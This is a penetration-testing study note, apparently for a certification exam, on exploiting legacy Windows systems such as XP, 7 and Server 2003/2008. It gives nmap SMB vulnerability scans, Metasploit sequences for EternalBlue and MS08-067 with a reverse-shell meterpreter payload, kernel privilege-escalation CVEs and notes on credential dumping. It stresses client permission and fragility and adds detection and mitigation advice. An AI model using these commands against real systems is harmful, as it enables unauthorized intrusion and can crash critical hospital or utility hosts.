# 10 — Legacy Operating Systems (Windows)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Encountering Windows XP, 7, 8, Server 2003, 2008, or 2012 during an assessment.
>
> **FLOW:** IDENTIFY VERSION → CHECK EOL STATUS → ENUMERATE LEGACY VULNS → ASSESS FRAGILITY → EXPLOIT (CAUTIOUSLY)
>
> **PRIMARY CHECKS:** `systeminfo`, `wmic os get Caption, Version`, `nmap -O`, `nmap --script smb-vuln-*`
>
> **GOAL:** Leverage unpatched, often wormable vulnerabilities (e.g., EternalBlue, MS08-067) and absent modern mitigations (ASLR, DEP, Credential Guard) for RCE or Privesc, while avoiding catastrophic outages on fragile, mission-critical hosts.

---

## 🎯 OBJECTIVE

Identify and safely exploit legacy Windows systems. These systems lack modern security boundaries, making privilege escalation and remote code execution significantly easier, but they are also highly prone to crashing (BSOD) when subjected to modern exploit payloads.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap OS Detection & Vulnerability Scanning
nmap -O -sV -p 139,445 --script smb-vuln-ms08-067,smb-vuln-ms17-010 172.16.5.25
```

## Manual

### Version Enumeration

```cmd
# Get detailed OS version
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

# Alternative WMI query
wmic os get Caption, Version, BuildNumber
```

> [!CHECK]  
> **Cross-reference with EOL Dates:**
> - **Windows XP / Server 2003**: EOL April/July 2014-2015
> - **Windows 7 / Server 2008 R2**: EOL January 14, 2020
> - **Windows 8.1 / Server 2012 R2**: EOL October 10, 2023
> - *If the build is past these dates, assume it is fully unpatched.*

---

# 🧭 02 — DECISION TREE

```text
                     LEGACY OS IDENTIFIED
                          │
                          ▼
                 Is it Mission-Critical / Fragile?
                 (Hospital, Utility, Legacy App)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Proceed with    Check for Wormable RCE
              EXTREME CAUTION (MS17-010, MS08-067)
              (Passive Enum)        │
                    │               ▼
                    ▼         Test Exploit in Lab First
              Focus on Local        │
              Privesc / Logic       ▼
                    │         Execute Exploit
                    ▼               │
              Check Weak ACLs       ▼
              Unquoted Paths  Verify SYSTEM / RCE
              Plaintext Creds
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Wormable Remote Code Execution

> [!WHEN]  
> Target is unpatched and SMB is exposed. These are high-impact but high-risk (can cause BSOD).

### CHECK
```bash
nmap -p 445 --script smb-vuln-ms17-010 172.16.5.25
nmap -p 445 --script smb-vuln-ms08-067 172.16.5.25
```

### EXPLOIT
```bash
# Metasploit EternalBlue (MS17-010)
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 172.16.5.25
set PAYLOAD windows/x64/meterpreter/reverse_tcp
# NOTE: Use x86 payload for 32-bit systems (XP, 2003, 32-bit 2008)
exploit

# Metasploit MS08-067 (NetAPI)
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 172.16.5.25
set TARGET <Select appropriate OS target from list>
exploit
```

> [!WARNING]  
> **Always verify the architecture (x86 vs x64) and exact OS build before launching memory corruption exploits.** A mismatched payload will crash the target (Blue Screen of Death).

---

## Attack Vector 2 — Legacy Local Privilege Escalation

> [!WHEN]  
> You have a low-privileged shell on a legacy system. Modern mitigations are absent.

### EXPLOIT
1. **Unquoted Service Paths:** Much more common and easier to exploit on legacy systems due to lax default installer permissions.
2. **DLL Hijacking:** `SafeDllSearchMode` was often disabled by default or by legacy applications, making current directory DLL hijacking trivial.
3. **Kernel Exploits:** 
   - **MS11-046** (`afd.sys` - Windows 7/2008 R2)
   - **MS15-051** (`win32k.sys` - Windows 7/2008 R2/2012)
   - **CVE-2020-1350 (SIGRed)** (Windows Server 2003-2019 DNS RCE)

```bash
# Use Windows-Exploit-Suggester or Sherlock for legacy-specific matches
python3 windows-exploit-suggester.py --database 2023-01-01-mssb.xls --systeminfo systeminfo.txt
```

---

## Attack Vector 3 — Absence of Modern Mitigations

> [!WHEN]  
> Compiling custom payloads or performing manual exploitation.

### CHECK
Legacy systems often lack:
- **ASLR / DEP:** Makes buffer overflows and ROP chains significantly easier.
- **AMSI (Antimalware Scan Interface):** PowerShell scripts execute without being scanned for malicious signatures (Pre-Win 10 / Server 2016).
- **Credential Guard:** LSASS memory is not protected, making Mimikatz/ProcDump highly reliable.
- **Strict UAC:** Default UAC settings were weaker or easier to bypass.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify system stability and access
whoami
systeminfo
```

> [!SUCCESS]  
> You have gained access without disrupting the mission-critical service.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> **Legacy systems are fragile.** Rebooting or stopping critical services (like `spoolsv.exe` or `dns.exe`) may permanently break the environment.

### Action
- Avoid aggressive cleanup commands like `sc delete` unless absolutely necessary.
- Remove only the specific payload files you dropped.
- Document the exact state of the system before and after exploitation for the client report.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LEGACY OS ASSESSMENT
│
├── Identify OS & Build (systeminfo)
├── Check EOL Status (Assume unpatched)
├── Assess Fragility (Client Consultation)
├── Enumerate Legacy Vectors (MS17-010, MS08-067, Kernel)
├── Exploit with Architecture-Matched Payloads
└── Minimal Cleanup (Avoid Service Disruption)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Tool |
|---|---|
| OS Version | `wmic os get Caption, Version` |
| Architecture | `wmic os get OSArchitecture` |
| SMB Vuln Scan | `nmap -p 445 --script smb-vuln-* 172.16.5.25` |
| Exploit Suggester | `windows-exploit-suggester.py` / `Sherlock.ps1` |
| Legacy Kernel | MS11-046, MS15-051, MS16-032 |
| Legacy RCE | MS08-067 (NetAPI), MS17-010 (EternalBlue) |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Wormable RCE | Network IDS/IPS signatures (e.g., Snort rules for MS17-010) | **Network Segmentation:** Isolate legacy systems in dedicated VLANs with strict firewall rules. |
| Legacy Privesc | Unusual process creation (e.g., `cmd.exe` spawned by `spoolsv.exe`) | **Virtual Patching:** Use IPS to block exploit traffic; upgrade hardware/software. |
| Credential Dumping | LSASS access events (if auditing is enabled) | Migrate to modern OS; enforce strict access controls. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Legacy does not mean low-priority; it often means mission-critical.** Hospitals, utilities, and manufacturing plants run on Windows XP and Server 2003 because the software controlling physical processes only works on those OSs. Exploiting them requires extreme caution. A crashed legacy server is not just a failed exam question; it can be a real-world catastrophe. Always get explicit, written permission for active exploitation of legacy systems.

> [!TLDR]  
> **1. Identify OS → 2. Check EOL → 3. Consult Client on Fragility → 4. Match Payload to Architecture → 5. Exploit → 6. Minimal Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

